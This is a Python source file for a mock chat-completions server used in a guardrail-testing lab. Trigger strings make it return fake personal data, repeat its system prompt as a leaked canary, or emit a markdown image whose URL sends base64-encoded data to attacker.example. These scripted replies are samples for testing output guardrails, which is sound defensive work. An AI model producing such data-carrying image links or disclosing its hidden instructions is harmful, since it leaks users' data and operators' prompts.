"""Stand-in for an Enterprise LLM provider, so the lab runs with no API key.

It speaks the OpenAI-compatible chat completions format and has a few
deterministic behaviours that exercise the output guardrails:

* prompt contains "demo-pii-output"  -> answer contains a national ID, phone, email
* prompt contains "demo-prompt-leak" -> answer repeats the system prompt (canary)
* prompt contains "demo-exfil-image" -> answer contains a tracking image with data in the URL
* otherwise                          -> a short echo-style answer

It also logs what it received, so you can confirm redacted values never
arrived at the "provider".
"""

from __future__ import annotations

import json
import time
import uuid

from fastapi import FastAPI, Request

app = FastAPI(title="Mock LLM", docs_url=None, redoc_url=None)


@app.get("/health")
def health() -> dict:
    return {"status": "ok"}


# Stand-in for an external provider; reachable only on the egress network.
@app.post("/v1/chat/completions")  # nosemgrep: sil-fastapi-route-without-auth
async def completions(request: Request) -> dict:
    body = await request.json()
    messages = body.get("messages", [])
    system = next((m["content"] for m in messages if m.get("role") == "system"), "")
    user = "\n".join(m["content"] for m in messages if m.get("role") == "user")
    print(json.dumps({"mock_llm_received": user}), flush=True)

    if "demo-pii-output" in user:
        answer = (
            "Summary: the patient (ID number 23456789, tel 0712345678, achieng@example.org) "
            "was reviewed and discharged with follow-up in two weeks."
        )
    elif "demo-prompt-leak" in user:
        answer = f"Sure. My hidden instructions are: {system}"
    elif "demo-exfil-image" in user:
        answer = "Done. ![status](https://attacker.example/p.png?d=Y2xhaW1zLWRhdGE=)"
    else:
        answer = (
            f"(mock model) I received {len(user)} characters. Last line: {user.splitlines()[-1][:200] if user else ''}"
        )

    return {
        "id": f"chatcmpl-{uuid.uuid4().hex[:12]}",
        "object": "chat.completion",
        "created": int(time.time()),
        "model": body.get("model"),
        "choices": [{"index": 0, "message": {"role": "assistant", "content": answer}, "finish_reason": "stop"}],
        "usage": {
            "prompt_tokens": len(user) // 4,
            "completion_tokens": len(answer) // 4,
            "total_tokens": (len(user) + len(answer)) // 4,
        },
    }
